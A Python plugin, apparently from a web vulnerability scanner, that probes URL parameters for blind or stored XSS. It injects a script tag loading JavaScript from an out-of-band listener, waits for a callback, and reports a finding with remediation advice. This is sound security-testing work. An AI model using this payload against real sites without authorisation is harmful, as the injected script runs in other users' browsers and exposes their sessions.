"""Blind / stored XSS: inject a script that calls the listener."""

from __future__ import annotations

from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity


class BlindXss(PocPlugin):
    id = "poc.xss_blind"
    name = "Blind / stored XSS"
    description = "Injects a script tag pointing at the listener and waits for a browser."
    version = "1.0.1"
    order = 42
    needs = ("oob", "params")

    def run(self, ctx: PocContext) -> None:
        oob = ctx.config.get("_oob")
        if oob is None:
            return
        timeout = float(ctx.config.get("oob_timeout", 20) or 20)

        for url, param in ctx.pick("xss", limit=8):
            token = oob.new_token()
            payload = f'<script src="{oob.url_for(token, "xss.js")}"></script>'
            res = ctx.get(ctx.url_with(url, param, payload))
            if res is None or res.blocked:
                continue
            hit = oob.wait(token, timeout=timeout)
            if hit is None:
                continue
            ctx.emit(
                title="Blind XSS payload called back",
                severity=Severity.HIGH, status=Status.CONFIRMED,
                confidence="high", category="poc.xss_blind",
                url=url, param=param, method="GET",
                evidence=ctx.evidence_block(res, res)
                         + f"\n--- callback ---\n{hit.method} {hit.path} from {hit.remote}",
                description="A script injected into the parameter was loaded by a "
                            "browser that reached the listener, so the sink executes "
                            "markup instead of escaping it.",
                impact="Blind or stored context runs for staff and other visitors, "
                       "which reaches sessions the injecting user cannot see.",
                remediation="Escape on output for the sink context and set a "
                            "Content-Security-Policy with a script-src allowlist.",
                cwe="CWE-79", owasp="A03:2021",
                tags=["xss", "blind", "oob"])
            return
